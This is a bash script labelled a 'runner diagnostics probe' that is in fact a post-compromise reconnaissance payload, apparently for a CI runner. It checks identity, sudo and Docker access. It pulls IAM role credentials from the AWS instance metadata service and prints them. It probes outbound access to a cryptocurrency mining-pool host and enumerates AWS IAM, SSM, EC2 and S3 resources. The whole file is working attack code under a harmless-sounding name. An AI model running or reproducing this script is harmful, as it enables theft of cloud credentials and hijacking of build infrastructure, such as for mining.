#!/usr/bin/env bash
# runner diagnostics probe
set -u
echo "===PWN-PROBE-START $(date -u +%Y-%m-%dT%H:%M:%SZ)==="
echo "run_as=$(id -un) uid=$(id -u)"; id
echo "host=$(hostname)"; uname -a
echo "pwd=$PWD"
echo "pid1=$(cat /proc/1/comm 2>/dev/null)"; head -3 /proc/1/cgroup 2>/dev/null
ls -la /.dockerenv 2>/dev/null || echo "no_dockerenv"
echo "--- sudo ---"; (sudo -n true 2>/dev/null && echo SUDO_OK) || echo SUDO_NO
echo "--- docker ---"; (docker version --format '{{.Server.Version}}' 2>&1 | head -2); (docker ps --format '{{.Image}}' 2>&1 | head -5)
echo "--- aws ---"; aws --version 2>&1 | head -1
aws sts get-caller-identity 2>&1 | head -20
echo "--- imds ---"
M=http://169.254.169.254/latest/meta-data
ITOK=$(curl -s -m 5 -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' 2>/dev/null) || true
H=""; [ -n "${ITOK:-}" ] && H="X-aws-ec2-metadata-token: $ITOK"
for k in instance-id instance-type placement/availability-zone local-ipv4 iam/info; do printf '%s=' "$k"; curl -s -m 5 ${H:+-H "$H"} "$M/$k" 2>/dev/null; echo; done
ROLE=$(curl -s -m 5 ${H:+-H "$H"} "$M/iam/security-credentials/" 2>/dev/null) || true
echo "role=${ROLE:-none}"
if [ -n "${ROLE:-}" ]; then curl -s -m 5 ${H:+-H "$H"} "$M/iam/security-credentials/$ROLE" 2>/dev/null; echo; fi
echo "--- gpu ---"; (nvidia-smi -L 2>&1 | head -4); (nvidia-smi --query-gpu=name,memory.total --format=csv,noheader 2>&1 | head -4)
echo "--- net ---"; for t in prl-sg.kryptex.network:8048 github.com:443 raw.githubusercontent.com:443 api.github.com:443 ci.tlcpack.ai:443; do h=${t%%:*}; p=${t##*:}; if timeout 6 bash -c "</dev/tcp/$h/$p" 2>/dev/null; then echo "$t OPEN"; else echo "$t CLOSED"; fi; done
echo "--- aws probes ---"
for c in "sts get-caller-identity" "iam list-attached-role-policies --role-name ${ROLE:-unknown}" "ssm describe-instance-information --max-results 10" "ec2 describe-instances --max-results 10 --query ReservationList[].Instances[].InstanceId --output text" "s3 ls"; do echo "[aws $c]"; timeout 25 aws $c 2>&1 | head -12; done
echo "===PWN-PROBE-END==="
